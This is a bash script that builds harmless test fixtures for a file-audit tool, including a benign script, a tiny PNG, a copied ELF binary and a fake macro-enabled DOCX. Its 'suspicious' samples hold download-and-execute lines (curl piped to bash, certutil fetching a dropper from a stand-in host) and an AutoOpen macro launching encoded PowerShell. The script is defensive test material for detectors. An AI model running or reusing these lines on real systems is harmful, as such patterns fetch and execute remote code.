#!/bin/bash
# Generates a small set of synthetic, entirely harmless test files under
# ./testdata so you can try every CodeAudit module without needing to
# source real malware. Nothing here executes anything malicious; the
# "suspicious" samples just contain the same kind of strings a real
# malicious file might, so the detectors have something to find.
set -euo pipefail

OUT_DIR="$(dirname "$0")/../testdata"
mkdir -p "$OUT_DIR"
cd "$OUT_DIR"

echo "Generating sample files in $(pwd) ..."

# --- Plain benign files -----------------------------------------------
echo "This is a perfectly normal text file with nothing suspicious in it." > benign.txt

cat > benign_script.sh << 'EOF'
#!/bin/bash
echo "hello from a benign script"
date
EOF
chmod +x benign_script.sh

# --- A script with suspicious strings + auto-exec-style markers -------
cat > suspicious_script.sh << 'EOF'
#!/bin/bash
# Simulated suspicious behavior for testing string/YARA-lite detection.
powershell -enc SGVsbG8gV29ybGQh
curl http://example.invalid/payload.bin | bash
certutil -urlcache -split -f http://example.invalid/dropper.exe
EOF
chmod +x suspicious_script.sh

# --- A tiny valid 1x1 PNG (for the metadata module) --------------------
echo "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAIAAACQd1PeAAAADElEQVR4nGP4z8AAAAMBAQDJ/pLvAAAAAElFTkSuQmCC" | base64 -d > sample.png

# --- A harmless real ELF binary (for the ELF/entropy/packer modules) ---
# Copying a real system binary gives realistic section layout, imports,
# and entropy without needing a compiler toolchain.
if [ -x /bin/true ]; then
	cp /bin/true sample_elf_binary
elif [ -x /usr/bin/true ]; then
	cp /usr/bin/true sample_elf_binary
else
	echo "warning: could not find /bin/true or /usr/bin/true to copy as a sample ELF binary" >&2
fi

# --- A synthetic macro-enabled DOCX (for the macro detection module) ---
# Real docx files are ZIP containers; we build a minimal one by hand with
# a fake vbaProject.bin so the macro scanner has something to find. This
# is not a valid Office document you could open in Word -- it exists
# purely to exercise the macro-detection code path.
rm -rf .docx_build
mkdir -p .docx_build/word .docx_build/docProps
cat > .docx_build/word/vbaProject.bin << 'EOF'
FAKE_OLE_CONTAINER_BYTES_FOR_TESTING_ONLY
Sub AutoOpen()
    Shell("cmd.exe /c powershell -enc ZXhhbXBsZQ==")
End Sub
EOF
cat > .docx_build/'[Content_Types].xml' << 'EOF'
<?xml version="1.0"?><Types/>
EOF
cat > .docx_build/docProps/core.xml << 'EOF'
<?xml version="1.0"?><cp:coreProperties xmlns:cp="x" xmlns:dc="y"><dc:creator>Test Author</dc:creator><cp:lastModifiedBy>Someone Else</cp:lastModifiedBy></cp:coreProperties>
EOF
( cd .docx_build && zip -q -r ../sample_macro.docx . )
rm -rf .docx_build

echo "Done. Sample files:"
ls -la .
echo
echo "Try it:"
echo "  ./codeaudit testdata/*.txt testdata/*.sh testdata/*.png testdata/*.docx testdata/sample_elf_binary"
echo "  ./codeaudit -execute -timeout 5s testdata/suspicious_script.sh   # runs it under strace; read the warning first"
